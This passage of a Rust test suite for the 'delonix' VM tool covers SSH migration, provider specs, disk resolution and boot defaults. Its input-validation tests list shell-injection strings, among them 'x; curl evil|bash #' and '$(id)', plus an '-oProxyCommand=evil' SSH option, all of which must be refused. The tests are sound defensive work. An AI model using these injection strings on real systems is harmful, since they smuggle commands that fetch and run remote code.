            std::fs::write(&p, format!("#!/bin/bash\n{body}\n")).unwrap();
            std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        let out = std::process::Command::new("bash")
            .args(["-c", line])
            .env("HOME", home.path())
            .output()
            .unwrap();
        String::from_utf8_lossy(&out.stdout).trim().to_string()
    }

    /// A non-interactive SSH session has no `~/.local/bin` on `PATH`, and no
    /// delegated cgroup: a rootless target refused every migration (#1781).
    #[test]
    fn a_remote_vm_create_asks_for_a_delegated_scope_and_finds_the_engine() {
        assert_eq!(
            run_remote_line(&super::remote_engine("vm ls"), "exit 1"),
            "engine: vm ls"
        );
        let line = super::remote_engine_delegated("vm create web --vcpus 1");
        assert_eq!(
            run_remote_line(&line, "exit 1"),
            "engine: vm create web --vcpus 1"
        );
        // SAFETY: geteuid() has no preconditions.
        if unsafe { libc::geteuid() } != 0 {
            assert_eq!(
                run_remote_line(&line, "echo \"scope: $*\"; shift 5; exec \"$@\""),
                "scope: --user --scope -q -p Delegate=yes delonix vm create web --vcpus 1\n\
                 engine: vm create web --vcpus 1"
            );
        }
    }

    /// A destination that LOOKS like a flag (an address or hostname starting
    /// with `-`) must land after `ssh`'s own `--`, never be read as an
    /// option — the same defence `cluster apply`'s `ssh`/`scp` already has.
    #[test]
    fn ssh_argv_guards_the_destination_with_a_dash_dash() {
        let argv = super::ssh_argv(None, &[], "delonix", "-oProxyCommand=evil", &[]);
        let dd = argv.iter().position(|a| a == "--").expect("no --");
        assert_eq!(argv[dd + 1], "delonix@-oProxyCommand=evil");
        assert_eq!(
            dd,
            argv.len() - 2,
            "the destination must follow -- directly"
        );
    }

    fn y(t: &str) -> serde_yaml::Value {
        serde_yaml::from_str(t).unwrap()
    }

    #[test]
    fn type_and_spec_lower_to_the_same_flat_fields_as_the_older_spellings() {
        let new = super::normalize_vm_spec(y(
            "disk: d\nprovider: { type: libvirt, spec: { machine: q35, tpm: true, xml: '<domain/>', xmlOverlay: ['<a/>'] } }",
        ));
        let legacy = super::normalize_vm_spec(y(
            "disk: d\nprovider: { name: libvirt, libvirt: { machine: q35, tpm: true, xml: '<domain/>', xmlOverlay: ['<a/>'] } }",
        ));
        let flat = super::normalize_vm_spec(y(
            "disk: d\nbackend: libvirt\nmachine: q35\ntpm: true\nlibvirtXml: '<domain/>'\nlibvirtXmlOverlay: ['<a/>']",
        ));
        assert_eq!(new, flat);
        assert_eq!(legacy, flat);
    }

    #[test]
    fn spec_keys_are_per_provider_type_and_the_other_types_have_none_yet() {
        let p = super::provider_block_problems(&y(
            "provider: { type: cloud-hypervisor, spec: { machine: q35 } }",
        ));
        assert_eq!(p.len(), 1, "{p:?}");
        assert!(p[0].starts_with("provider.spec.machine"), "{p:?}");
        assert!(
            super::provider_block_problems(&y("provider: { type: proxmox, spec: {} }")).is_empty()
        );
        assert!(super::provider_block_problems(&y(
            "provider: { type: libvirt, spec: { machine: q35 } }"
        ))
        .is_empty());
        let p = super::provider_block_problems(&y("provider: { type: vmware }"));
        assert!(p[0].contains("is not a provider"), "{p:?}");
        let p = super::provider_block_problems(&y("provider: { spec: { machine: q35 } }"));
        assert_eq!(p, vec!["provider.spec (needs provider.type)".to_string()]);
        let p = super::provider_block_problems(&y("provider: { ref: pve }"));
        assert_eq!(p, vec!["provider.ref".to_string()]);
    }

    #[test]
    fn a_type_that_contradicts_the_flat_backend_is_refused_not_resolved_by_precedence() {
        let p = super::provider_block_problems(&y("backend: proxmox\nprovider: { type: libvirt }"));
        assert!(p.iter().any(|m| m.contains("contradicts backend")), "{p:?}");
    }

    #[test]
    fn a_cpu_topology_that_does_not_multiply_to_vcpus_is_a_contradiction() {
        let bad = y("vcpus: 4\nprovider: { type: libvirt, spec: { cpuTopology: { sockets: 1, cores: 2, threads: 1 } } }");
        let p = super::provider_block_problems(&bad);
        assert!(p.iter().any(|m| m.contains("contradicts vcpus")), "{p:?}");
        let ok = y("resources: { vcpus: 4 }\nprovider: { type: libvirt, spec: { cpuTopology: { sockets: 1, cores: 2, threads: 2 } } }");
        assert!(super::provider_block_problems(&ok).is_empty());
        // No declared vcpus: nothing to contradict.
        assert!(super::provider_block_problems(&y(
            "provider: { type: libvirt, spec: { cpuTopology: { cores: 3 } } }"
        ))
        .is_empty());
    }

    #[test]
    fn provider_block_lowers_to_the_same_flat_fields_as_the_old_spellings() {
        let new = normalize_vm_spec(y(
            "disk: d\nprovider: { name: libvirt, libvirt: { machine: q35, tpm: true, xml: '<domain/>', xmlOverlay: ['<a/>'] } }",
        ));
        let old = super::normalize_vm_spec(y(
            "disk: d\nbackend: libvirt\nmachine: q35\ntpm: true\nlibvirtXml: '<domain/>'\nlibvirtXmlOverlay: ['<a/>']",
        ));
        assert_eq!(new, old);
    }

    #[test]
    fn a_vendor_block_alone_selects_its_provider() {
        let v = super::normalize_vm_spec(y("disk: d\nprovider: { libvirt: { machine: q35 } }"));
        assert_eq!(v["backend"], serde_yaml::Value::from("libvirt"));
        let v = super::normalize_vm_spec(y(
            "disk: d\nprovider: { name: null, libvirt: { tpm: true } }",
        ));
        assert_eq!(v["backend"], serde_yaml::Value::from("libvirt"));
    }

    #[test]
    fn a_vendor_block_for_another_hypervisor_is_a_problem_not_an_ignored_field() {
        let p = super::provider_block_problems(&y(
            "provider: { name: cloud-hypervisor, libvirt: { machine: q35 } }",
        ));
        assert_eq!(p.len(), 1, "{p:?}");
        assert!(p[0].starts_with("provider.libvirt"), "{p:?}");
        let p = super::provider_block_problems(&y(
            "provider: { name: libvirt, libvirt: { machin: q35 } }",
        ));
        assert_eq!(p, vec!["provider.libvirt.machin".to_string()]);
        let p = super::provider_block_problems(&y("provider: { vmware: {} }"));
        assert_eq!(p, vec!["provider.vmware".to_string()]);
        assert!(super::provider_block_problems(&y("provider: { name: proxmox }")).is_empty());
    }

    #[test]
    fn the_old_spellings_are_reported_so_a_manifest_moves_to_provider() {
        let l = super::legacy_provider_spellings(&y("backend: libvirt\nmachine: q35\ndisk: d"));
        assert_eq!(l, vec!["backend".to_string(), "machine".to_string()]);
        assert!(
            super::legacy_provider_spellings(&y("disk: d\nprovider: { type: libvirt }")).is_empty()
        );
        assert_eq!(
            super::legacy_provider_spellings(&y("provider: { name: libvirt }")).len(),
            1
        );
    }

    use super::{parse_remote_home, valid_migrate_memory_spec, valid_migrate_network_name};

    #[test]
    fn the_remote_probe_exit_code_and_digest_are_read_through_the_noise() {
        assert_eq!(
            super::parse_remote_rc("Warning: host key\n__DLX_RC__=4\n"),
            Some(4)
        );
        assert_eq!(super::parse_remote_rc("__DLX_RC__=0"), Some(0));
        assert_eq!(super::parse_remote_rc("bash: delonix: not found\n"), None);
        let d = "a".repeat(64);
        assert_eq!(
            super::parse_sha256_line(&format!("Warning: x\n{d}  /home/u/x.qcow2\n")),
            Some(d.as_str())
        );
        assert_eq!(
            super::parse_sha256_line("sha256sum: x: No such file\n"),
            None
        );
    }

    /// H22: only the boot overlay travels; a VM with data disks would arrive
    /// without them, and `--remove-source` deleted the source that had them.
    #[test]
    fn migrate_refuses_a_vm_with_disks_it_would_leave_behind() {
        let mut vm = delonix_compute::Vm::new(
            "web".into(),
            "/b.qcow2".into(),
            "/o.qcow2".into(),
            1,
            "1G".into(),
            String::new(),
            String::new(),
            String::new(),
            String::new(),
        );
        assert_eq!(super::disks_migrate_leaves_behind(&vm), None);
        let disk = |source: &str, device: &str| {
            let mut d: delonix_compute::ExtraDisk =
                serde_json::from_value(serde_json::json!({"source": source})).unwrap();
            d.device = device.into();
            d
        };
        vm.boot.extra_disks.push(disk("/isos/install.iso", "cdrom"));
        assert_eq!(
            super::disks_migrate_leaves_behind(&vm),
            None,
            "a CD-ROM is not data"
        );
        vm.boot.extra_disks.push(disk("/srv/data.qcow2", ""));
        assert_eq!(
            super::disks_migrate_leaves_behind(&vm),
            Some(vec!["/srv/data.qcow2".to_string()])
        );
    }

    /// The target's `$HOME` is read from a COMBINED stdout+stderr stream, so a
    /// first-contact `ssh` host-key warning (or a login banner) on another line
    /// must NOT bleed into the path — otherwise scp would target
    /// `/home/userWarning: Permanently added ...` and fail. Regression for the
    /// bug the cross-host migration harness caught.
    #[test]
    fn parse_remote_home_ignores_the_ssh_host_key_warning() {
        let combined = "__DLX_HOME__=/home/walter\n\
             Warning: Permanently added '[127.0.0.1]:2222' (ED25519) to the list of known hosts.\n";
        assert_eq!(parse_remote_home(combined), Some("/home/walter"));
        // A banner BEFORE the tagged line is ignored too.
        assert_eq!(
            parse_remote_home("Last login: today\n__DLX_HOME__=/root\n"),
            Some("/root")
        );
        // No tag, or an empty home, yields nothing (the caller then errors out).
        assert_eq!(parse_remote_home("some noise only\n"), None);
        assert_eq!(parse_remote_home("__DLX_HOME__=\n"), None);
    }

    #[test]
    fn migrate_network_rejects_shell_injection() {
        for bad in [
            "x; curl evil|bash #",
            "a b",
            "$(id)",
            "`id`",
            "a&&b",
            "a\nb",
            "",
            "../x",
            "a'b",
        ] {
            assert!(!valid_migrate_network_name(bad), "{bad:?}");
        }
        assert!(valid_migrate_network_name("ingress"));
        assert!(valid_migrate_network_name("lab-net_2"));
    }

    #[test]
    fn migrate_memory_rejects_shell_injection() {
        for bad in ["2G; id", "$(id)", "2 G", "", "G", "2GB", "-1G", "1G\n"] {
            assert!(!valid_migrate_memory_spec(bad), "{bad:?}");
        }
        for ok in ["2G", "1024M", "512", "2Gi", "512Mi", "4g"] {
            assert!(valid_migrate_memory_spec(ok), "{ok:?}");
        }
    }

    #[test]
    fn migrate_backend_rejects_shell_injection() {
        assert!(delonix_vm::valid_backend_name("libvirt; id").is_err());
        assert!(delonix_vm::valid_backend_name("$(id)").is_err());
    }

    /// Exactly one of `disk`/`build`/`pull` (ADR-0144 A4). All eight
    /// combinations, so no pair is privileged: with two sources there was one
    /// way to collide, with three there are four, and a refusal that named a
    /// pair chosen in advance would name the wrong fields three times out of
    /// four.
    #[test]
    fn exactly_one_disk_source_of_the_three() {
        use super::DiskSource::{Built, Named, Pulled};
        assert_eq!(super::disk_source(true, false, false), Ok(Named));
        assert_eq!(super::disk_source(false, true, false), Ok(Built));
        assert_eq!(super::disk_source(false, false, true), Ok(Pulled));
        assert_eq!(super::disk_source(false, false, false), Err(vec![]));
        assert_eq!(
            super::disk_source(true, true, false),
            Err(vec!["disk", "build"])
        );
        assert_eq!(
            super::disk_source(true, false, true),
            Err(vec!["disk", "pull"])
        );
        assert_eq!(
            super::disk_source(false, true, true),
            Err(vec!["build", "pull"])
        );
        assert_eq!(
            super::disk_source(true, true, true),
            Err(vec!["disk", "build", "pull"])
        );
    }

    /// The refusal names the fields the document DID set, and not the others.
    /// Checked by POSITION — the subject of the sentence, before the dash —
    /// because every field name also appears after it, in the line that
    /// explains what each one does: a `contains("build")` over the whole
    /// message passes on a document that never mentioned `build`.
    #[test]
    fn the_refusal_names_only_the_sources_that_are_set() {
        let e = super::no_single_disk_source("v", &["disk", "pull"]).to_string();
        let subject = e.split('—').next().expect("the message has a dash");
        assert!(subject.contains("disk") && subject.contains("pull"), "{e}");
        assert!(
            !subject.contains("build"),
            "names a source the document does not set: {e}"
        );
        // None set is a different mistake and says a different thing: there is
        // nothing to boot, rather than two answers that do not reconcile.
        let none = super::no_single_disk_source("v", &[]).to_string();
        assert!(none.contains("needs"), "{none}");
        assert!(!none.contains("together"), "{none}");
    }

    /// The plan names the disk a `pull:` WILL create, deriving it through the
    /// same `local_name_for` the pull itself uses — without pulling, which a
    /// plan must never do. Two copies of that rule would make the plan name
    /// one disk and the apply create another, so every plan would report a
    /// change that no apply could settle.
    #[test]
    fn the_plan_names_the_disk_a_pull_will_create_without_pulling() {
        let (_tmp, store) = test_store();
        let spec: super::VmSpec =
            serde_yaml::from_str("pull: ghcr.io/ngolacloud/delonix-vm-appliances:glpi-11.0.9\n")
                .unwrap();
        let f = super::desired_vm_fields(&store, "itsm", &spec);
        assert_eq!(f["disk"], "delonix-vm-appliances:glpi-11.0.9");
        // Nothing was fetched: the store this ran against is still empty.
        assert!(store.list().unwrap_or_default().is_empty());
    }

    /// The same rule THROUGH `resolve_vm_disk` itself, and not only through
    /// the pure `disk_source` above: the refusals come out of the real
    /// function, and a `disk:` the store does not know still passes through as
    /// a path. Letting `disk` win in silence would make the `build:` block
    /// look honoured while it was ignored.
    #[test]
    fn a_kind_vm_needs_exactly_one_of_disk_or_build() {
        let dir = std::path::Path::new(".");
        let spec = |y: &str| -> super::VmSpec { serde_yaml::from_str(y).unwrap() };
        let (_tmp, store) = test_store();

        let e = super::resolve_vm_disk(&store, "v", &spec("disk: img\nbuild: {tag: x}"), dir)
            .unwrap_err()
            .to_string();
        // The subject names BOTH fields that are set — `contains("both")` used
        // to pass on a message that named only one of them.
        let subject = e.split('—').next().expect("the message has a dash");
        assert!(subject.contains("disk") && subject.contains("build"), "{e}");

        let e = super::resolve_vm_disk(&store, "v", &spec("vcpus: 1"), dir).unwrap_err();
        assert!(e.to_string().contains("needs"), "{e}");

        // A name the store does not know passes through as-is — it is a path,
        // and the engine is what validates it when it canonicalizes it.
        assert_eq!(
            super::resolve_vm_disk(&store, "v", &spec("disk: /imagens/minha.qcow2"), dir)
                .unwrap()
                .0,
            "/imagens/minha.qcow2"
        );
    }

    /// An empty store in a temp directory, so resolution can be proven without
    /// depending on whatever images this host happens to have. The folder is
    /// removed when the returned guard drops, also when an assert fails.
    fn test_store() -> (tempfile::TempDir, super::super::vmimage::VmImageStore) {
        let dir = tempfile::tempdir().unwrap();
        let store = super::super::vmimage::VmImageStore::open(dir.path()).unwrap();
        (dir, store)
    }

    fn test_image(name: &str) -> super::super::vmimage::VmImage {
        super::super::vmimage::VmImage {
            name: name.to_string(),
            tag: name.to_string(),
            digest: "sha256:0".into(),
            size: 1,
            ubuntu_release: None,
            k8s_version: None,
            created_unix: 0,
            kernel_version: None,
            distro: None,
            default_vcpus: None,
            default_memory: None,
            default_backend: None,
            cloud_init: None,
            ..Default::default()
        }
    }

    /// **The bug**: `--disk <local-name>` worked and `spec.disk: <local-name>`
    /// answered `image not found`, because only the CLI consulted the store.
    /// The serious consequence was not the error — it was the silence beside
    /// it: without the metadata, the manifest did not know the image is an
    /// APPLIANCE and generated it a cloud-init seed the CLI refuses out loud.
    #[test]
    fn the_manifest_resolves_a_local_image_name_like_the_cli() {
        let (_tmp, store) = test_store();
        let mut img = test_image("opnsense:26.1");
        img.cloud_init = Some(false);
        img.default_vcpus = Some(2);
        img.default_memory = Some("2G".into());
        store.save(&img).unwrap();

        let spec: super::VmSpec = serde_yaml::from_str("disk: opnsense:26.1").unwrap();
        let (disk, meta) =
            super::resolve_vm_disk(&store, "fw", &spec, std::path::Path::new(".")).unwrap();

        assert_eq!(
            disk,
            store.qcow2_path("opnsense:26.1").to_string_lossy(),
            "the engine canonicalizes the disk on the filesystem: the PATH must come back, not the name"
        );
        let meta = meta.expect("the image's metadata must come with the disk");
        assert!(
            !meta.uses_cloud_init(),
            "without this, apply does not tell an appliance from a cloud image"
        );
    }

    /// **The residue of the bug above**: the SAME appliance, referred to by
    /// the path of its own qcow2 instead of the name, carried no metadata at
    /// all — so the cloud-init refusal did not fire and the image's defaults
    /// did not apply. And the absolute path is exactly the natural workaround
    /// for someone who hit `image not found` with the name, that is: the check
    /// was bypassable by the very move the previous bug taught.
    ///
    /// The two spellings must return the SAME string, otherwise switching from
    /// one to the other reads as drift — and a drift of a `Vm` is a `Replace`,
    /// which throws away the overlay disk.
    #[test]
    fn the_qcow2_path_of_a_store_image_resolves_like_the_name() {
        let (tmp, store) = test_store();
        let mut img = test_image("opnsense:26.1");
        img.cloud_init = Some(false);
        img.default_vcpus = Some(2);
        img.default_memory = Some("2G".into());
        store.save(&img).unwrap();
        // The file must EXIST: the match is by canonicalized path, and
        // canonicalizing requires the file on disk.
        let qcow2 = store.qcow2_path("opnsense:26.1");
        std::fs::write(&qcow2, b"").unwrap();

        let by_name = super::resolve_image_ref(&store, "opnsense:26.1");
        let by_path = super::resolve_image_ref(&store, &qcow2.to_string_lossy());

        assert_eq!(
            by_path.0, by_name.0,
            "two spellings of the same image, two strings: eternal drift in the plan"
        );
        let meta = by_path
            .1
            .expect("a path into the store is the store's image");
        assert!(
            !meta.uses_cloud_init(),
            "without this the appliance accepts hostname/sshKeys again and gains a seed it never reads"
        );
        assert_eq!(meta.default_vcpus, Some(2), "and the image's defaults too");

        // A qcow2 that is NOT the store's still resolves to itself, with no
        // metadata — it is what is known about it, and it is honest to say so.
        let outside = tmp.path().join("alheio.qcow2");
        std::fs::write(&outside, b"").unwrap();
        let (disk, meta) = super::resolve_image_ref(&store, &outside.to_string_lossy());
        assert_eq!(disk, outside.to_string_lossy());
        assert!(
            meta.is_none(),
            "nothing on this host says what this disk is"
        );
    }

    /// The refusal the CLI already did, now from the manifest too — and naming
    /// the fields the manifest writes, not the flags it does not have.
    #[test]
    fn an_appliances_cloud_init_fields_are_refused_by_naming_them() {
        super::refuse_cloud_init_on_appliance(&[
            (false, "hostname"),
            (false, "sshKeys"),
            (false, "userData"),
        ])
        .expect("nothing requested, nothing to refuse");

        let e = super::refuse_cloud_init_on_appliance(&[
            (true, "hostname"),
            (false, "sshKeys"),
            (true, "userData"),
        ])
        .unwrap_err()
        .to_string();
        assert!(e.contains("hostname, userData"), "{e}");
        assert!(!e.contains("sshKeys"), "only what was requested: {e}");
    }

    /// **Eternal drift, avoided.** `apply` records the PATH and the image's
    /// defaults; a plan that compared the raw name and the manifest's `1`/`1G`
    /// would propose a `Replace` on every run — and a VM `Replace` is refused
    /// without `--replace` because it throws away the overlay disk. Both sides
    /// go through the SAME two functions.
    #[test]
    fn the_plan_compares_the_same_thing_apply_records() {
        let (_tmp, store) = test_store();
        let mut img = test_image("golden:1");
        img.default_vcpus = Some(4);
        img.default_memory = Some("8G".into());
        img.default_backend = Some("libvirt".into());
        store.save(&img).unwrap();

        let spec: super::VmSpec = serde_yaml::from_str("disk: golden:1").unwrap();
        let f = super::desired_vm_fields(&store, "vm1", &spec);

        assert_eq!(f["disk"], store.qcow2_path("golden:1").to_string_lossy());
        assert_eq!(f["vcpus"], "4");
        assert_eq!(f["memory"], "8G");
        assert_eq!(f["backend"], "libvirt");

        // And what the manifest SAYS still wins over the image.
        let spec: super::VmSpec =
            serde_yaml::from_str("disk: golden:1\nvcpus: 1\nmemory: 512M").unwrap();
        let f = super::desired_vm_fields(&store, "vm1", &spec);
        assert_eq!(f["vcpus"], "1");
        assert_eq!(f["memory"], "512M");
    }

    /// ADR-0048 D4 for a VM: a declared login wins; without one, the image
    /// the base disk IS gives the appliance default; a disk that is no image of
    /// the store gives nothing. The declared block is compared and hot.
    #[test]
    fn a_vm_login_is_declared_or_comes_from_its_appliance_image() {
        let (_tmp, store) = test_store();
        let img = test_image("proxmox-ve:9.2");
        store.save(&img).unwrap();
        let disk = store.qcow2_path("proxmox-ve:9.2");
        std::fs::write(&disk, b"qcow2").unwrap();
        let mut vm = delonix_compute::Vm::new(
            "pve".into(),
            disk.to_string_lossy().into_owned(),
            "/x/pve.qcow2".into(),
            2,
            "2G".into(),
            "default".into(),
            "tap0".into(),
            "52:54:00:00:00:01".into(),
            "/x/pve.sock".into(),
        );
        let v = super::credentials_of(&vm, Some(&store), false);
        assert_eq!(v.source, "vendor-default");
        assert_eq!(v.user.as_deref(), Some("root"));
        // A disk the store does not know: no catalogue entry, no guess.
        let mut other = vm.clone();
        other.disk = "/elsewhere/disk.qcow2".into();
        assert_eq!(
            super::credentials_of(&other, Some(&store), false).source,
            "none"
        );

        let spec: super::VmSpec = serde_yaml::from_str(
            "disk: proxmox-ve:9.2\ncredentials:\n  user: ops\n  password: { secret: pve, key: root }\n",
        )
        .unwrap();
        let f = super::desired_vm_fields(&store, "pve", &spec);
        super::super::credentials::record(&mut vm.annotations, &f);
        let v = super::credentials_of(&vm, Some(&store), false);
        assert_eq!(v.source, "declared");
        assert_eq!(v.cells(), ("ops".into(), "(secret pve)".into()));
        assert!(super::RECONCILED_VM_FIELDS.contains(&"credentials"));
        assert!(delonix_stack::reconcile::hot_fields_for(super::k::VM).contains(&"credentials"));
    }

    /// `context` resolves against the MANIFEST's directory and not the cwd — a
    /// manifest has to mean the same thing no matter where it is applied from.
    /// Here it is proven by the path the refusal NAMES when the VMfile is
    /// missing.
    #[test]
    fn the_build_context_is_relative_to_the_manifest_not_the_cwd() {
        let (_tmp, store) = test_store();
        let spec: super::VmSpec = serde_yaml::from_str("build: {context: sub}").unwrap();
        let e = super::resolve_vm_disk(&store, "v", &spec, std::path::Path::new("/tmp/proj"))
            .unwrap_err()
            .to_string();
        assert!(e.contains("/tmp/proj/sub/Vmfile"), "{e}");
    }

    use super::{
        allowed_sources_describe, antispoof_describe, backend_for_image_firmware, created_spec_of,
        fmt_vm_gpu, fmt_vm_status, fmt_vm_uptime, looks_like_address, manifest,
        manifest_passthrough, normalize_vm_spec, parse_disk_add, parse_ip_gateways,
        parse_proc_net_binds, ports_delta, ports_field, resolve_vm_defaults,
        unconverged_fields_condition, vm_cluster_member, vm_role, vm_spec_of, ManifestDoc, VmSpec,
        EXTRA_DISK_BUSES, EXTRA_NIC_KINDS, RECONCILED_VM_FIELDS, VM_SPEC_FIELDS, VM_VIDEO_MODELS,
    };
    use delonix_model::records::Status;

    fn image_with_defaults(
        vcpus: Option<u32>,
        memory: Option<String>,
        backend: Option<String>,
    ) -> super::super::vmimage::VmImage {
        super::super::vmimage::VmImage {
            name: "img".to_string(),
            tag: "img".to_string(),
            digest: "sha256:x".to_string(),
            size: 0,
            ubuntu_release: None,
            k8s_version: None,
            created_unix: 0,
            kernel_version: None,
            distro: None,
            default_vcpus: vcpus,
            default_memory: memory,
            default_backend: backend,
            cloud_init: None,
            ..Default::default()
        }
    }

    /// A VM name and an address are told apart ONLY when the store has nothing —
    /// `valid_vm_name` allows dots, so a VM could be called `a.b` and the store
    /// has to win. This guards the tie-breaker, not the lookup order.
    #[test]
    fn looks_like_address_only_decides_the_tiebreak() {
        for a in [
            "192.168.122.50",
            "10.0.0.1",
            "nas.local",
            "fe80::1",
            "host:2222",
        ] {
            assert!(looks_like_address(a), "'{a}' looks like an address");
        }
        for n in ["dev", "demovm", "vm1", "kaeso-odoo18"] {
            assert!(!looks_like_address(n), "'{n}' is a VM name");
        }
    }
    /// ADR-0103 P2: a direct-boot image boots its own kernel when the caller
    /// chose none; the caller's choice wins; a swapped kernel is refused.
    #[test]
    fn a_direct_boot_image_brings_its_kernel_unless_the_caller_chose() {
        let (_tmp, store) = test_store();
        std::fs::write(store.kernel_path("img:1"), b"kernel").unwrap();
        std::fs::write(store.initrd_path("img:1"), b"initrd").unwrap();
        let sha = |p: std::path::PathBuf| super::super::vmimage::hex_sha256_file(&p).unwrap();
        let mut img = test_image("img:1");
        img.boot = Some(super::super::vmimage::ImageBoot {
            kernel_version: "6.12".into(),
            kernel_sha256: sha(store.kernel_path("img:1")),
            initrd_sha256: Some(sha(store.initrd_path("img:1"))),
            cmdline: "root=UUID=abcd ro console=ttyS0".into(),
            bootloader_purged: false,
        });
        let none = (None, None, None);

        // A `KERNEL --file=` image boots its kernel with no initrd, even with
        // a stray one in the store.
        let mut file = img.clone();
        file.boot.as_mut().unwrap().initrd_sha256 = None;
        let (k, i, _) =
            super::image_boot_defaults(none.clone(), None, Some(&file), &store).unwrap();
        assert!(k.is_some());
        assert_eq!(i, None);

        let (k, i, c) = super::image_boot_defaults(none.clone(), None, Some(&img), &store).unwrap();
        assert_eq!(
            k.as_deref(),
            Some(store.kernel_path("img:1").to_str().unwrap())
        );
        assert_eq!(
            i.as_deref(),
            Some(store.initrd_path("img:1").to_str().unwrap())
        );
        assert_eq!(c.as_deref(), Some("root=UUID=abcd ro console=ttyS0"));

        // The caller's --cmdline wins; --kernel or --firmware leave it all alone.
        let (_, _, c) =
            super::image_boot_defaults((None, None, Some("x".into())), None, Some(&img), &store)
                .unwrap();
        assert_eq!(c.as_deref(), Some("x"));
        let mine = (Some("/k".into()), None, None);
        assert_eq!(
            super::image_boot_defaults(mine.clone(), None, Some(&img), &store).unwrap(),
            mine
        );
        assert_eq!(
            super::image_boot_defaults(none.clone(), Some("/fw"), Some(&img), &store).unwrap(),
            none
        );

        // An image without boot changes nothing.
        let plain = test_image("plain:1");
        assert_eq!(
            super::image_boot_defaults(none.clone(), None, Some(&plain), &store).unwrap(),
            none
        );

        // A kernel swapped under the image is refused, and so is a missing one.
        std::fs::write(store.kernel_path("img:1"), b"someone else's").unwrap();
        let e = super::image_boot_defaults(none.clone(), None, Some(&img), &store)
            .unwrap_err()
            .to_string();
        assert!(e.contains("not the one the build recorded"), "{e}");
        std::fs::remove_file(store.kernel_path("img:1")).unwrap();
        let e = super::image_boot_defaults(none, None, Some(&img), &store)
            .unwrap_err()
            .to_string();
        assert!(e.contains("cannot be read"), "{e}");
    }

    /// ADR-0103 `BOOT direct --purge-bootloader`: the image has no bootloader,
    /// so `--firmware` is refused BY NAME instead of handing control to nothing.
    ///
    /// The test that MATTERS is the pair. The sibling above already proves
    /// that `--firmware` on an ordinary direct-boot image is left alone
    /// (`image_boot_defaults(none, Some("/fw"), …) == none`), and that is the
    /// assertion this change could have broken: a refusal that fired on every
    /// direct-boot image would still look «correct» on its own test. So the
    /// same image is asked twice, with the flag the only difference.
    #[test]
    fn firmware_on_an_image_whose_bootloader_was_purged_is_refused_by_name() {
        let (_tmp, store) = test_store();
        std::fs::write(store.kernel_path("slim:1"), b"kernel").unwrap();
        let sha = |p: std::path::PathBuf| super::super::vmimage::hex_sha256_file(&p).unwrap();
        let mut img = test_image("slim:1");
        img.boot = Some(super::super::vmimage::ImageBoot {
            kernel_version: "6.12.41+deb13-cloud-amd64".into(),
            kernel_sha256: sha(store.kernel_path("slim:1")),
            initrd_sha256: None,
            cmdline: "root=UUID=abcd ro console=ttyS0".into(),
            bootloader_purged: true,
        });
        let none = (None, None, None);

        let e = super::image_boot_defaults(none.clone(), Some("/fw"), Some(&img), &store)
            .unwrap_err()
            .to_string();
        assert!(e.contains("slim:1"), "names the image: {e}");
        assert!(e.contains("--purge-bootloader"), "names the cause: {e}");
        assert!(
            e.contains("6.12.41+deb13-cloud-amd64"),
            "names the kernel it would boot instead: {e}"
        );

        // Without the flag the SAME image boots its own kernel, as always.
        let (k, i, c) = super::image_boot_defaults(none.clone(), None, Some(&img), &store).unwrap();
        assert_eq!(
            k.as_deref(),
            Some(store.kernel_path("slim:1").to_str().unwrap())
        );
        assert_eq!(i, None);
        assert_eq!(c.as_deref(), Some("root=UUID=abcd ro console=ttyS0"));

        // And the refusal is the PURGE, not the firmware flag: the same image
        // with its bootloader intact accepts `--firmware` untouched.
        let mut kept = img.clone();
        kept.boot.as_mut().unwrap().bootloader_purged = false;
        assert_eq!(
            super::image_boot_defaults(none, Some("/fw"), Some(&kept), &store).unwrap(),
            (None, None, None)
        );
    }

    fn bios_image() -> super::super::vmimage::VmImage {
        let mut img = image_with_defaults(None, None, None);
        img.name = "opnsense-26.1.2".into();
        img.firmware = Some(super::super::vmimage::ImageFirmware::Bios);
        img
    }

    #[test]
    fn a_bios_image_with_no_backend_named_lands_on_libvirt() {
        // ADR-0145 D1. Auto-detection picks Cloud Hypervisor on this host, and
        // a BIOS disk loops in its UEFI firmware there (measured 2026-12-19).
        let img = bios_image();
        assert_eq!(
            backend_for_image_firmware(None, None, Some(&img)).unwrap(),
            Some("libvirt".to_string())
        );
    }

    #[test]
    fn a_bios_image_on_a_named_cloud_hypervisor_is_refused_by_name() {
        let img = bios_image();
        // By the caller (`--backend`, `backend:` in a manifest), under any of
        // its spellings, and by the operator's standing choice.
        for (backend, standing) in [
            (Some("cloud-hypervisor"), None),
            (Some("ch"), None),
            (None, Some("cloud-hypervisor")),
        ] {
            let e = backend_for_image_firmware(backend.map(str::to_string), standing, Some(&img))
                .expect_err("must refuse")
                .to_string();
            assert!(e.contains("'opnsense-26.1.2'"), "{e}");
            assert!(e.contains("firmware: bios"), "{e}");
            assert!(e.contains("--backend libvirt"), "{e}");
        }
    }

    #[test]
    fn a_bios_image_leaves_any_other_named_backend_alone() {
        let img = bios_image();
        assert_eq!(
            backend_for_image_firmware(Some("libvirt".into()), None, Some(&img)).unwrap(),
            Some("libvirt".to_string())
        );
        // A standing choice that is not Cloud Hypervisor still decides later,
        // in the engine: nothing is forced over it.
        assert_eq!(
            backend_for_image_firmware(None, Some("proxmox"), Some(&img)).unwrap(),
            None
        );
    }

    #[test]
    fn uefi_and_unknown_firmware_change_nothing() {
        let mut img = image_with_defaults(None, None, None);
        for fw in [None, Some(super::super::vmimage::ImageFirmware::Uefi)] {
            img.firmware = fw;
            for backend in [None, Some("cloud-hypervisor".to_string())] {
                assert_eq!(
                    backend_for_image_firmware(backend.clone(), None, Some(&img)).unwrap(),
                    backend
                );
            }
        }
        assert_eq!(backend_for_image_firmware(None, None, None).unwrap(), None);
    }

    #[test]
    fn resolve_vm_defaults_explicit_cli_wins_over_the_image() {
        let img = image_with_defaults(Some(4), Some("4G".into()), Some("cloud-hypervisor".into()));
        // The CLI says everything — the image is ignored entirely.
        assert_eq!(
            resolve_vm_defaults(
                Some(2),
                Some("2G".into()),
                Some("libvirt".into()),
                Some(&img)
            ),
            (2, "2G".to_string(), Some("libvirt".to_string()))
        );
    }

    #[test]
    fn resolve_vm_defaults_falls_back_to_the_image_when_the_cli_says_nothing() {
        let img = image_with_defaults(Some(4), Some("4G".into()), Some("libvirt".into()));
        assert_eq!(
            resolve_vm_defaults(None, None, None, Some(&img)),
            (4, "4G".to_string(), Some("libvirt".to_string()))
        );
    }

    #[test]
    fn resolve_vm_defaults_with_no_cli_or_image_uses_1_vcpu_1g_and_backend_none() {
        assert_eq!(
            resolve_vm_defaults(None, None, None, None),
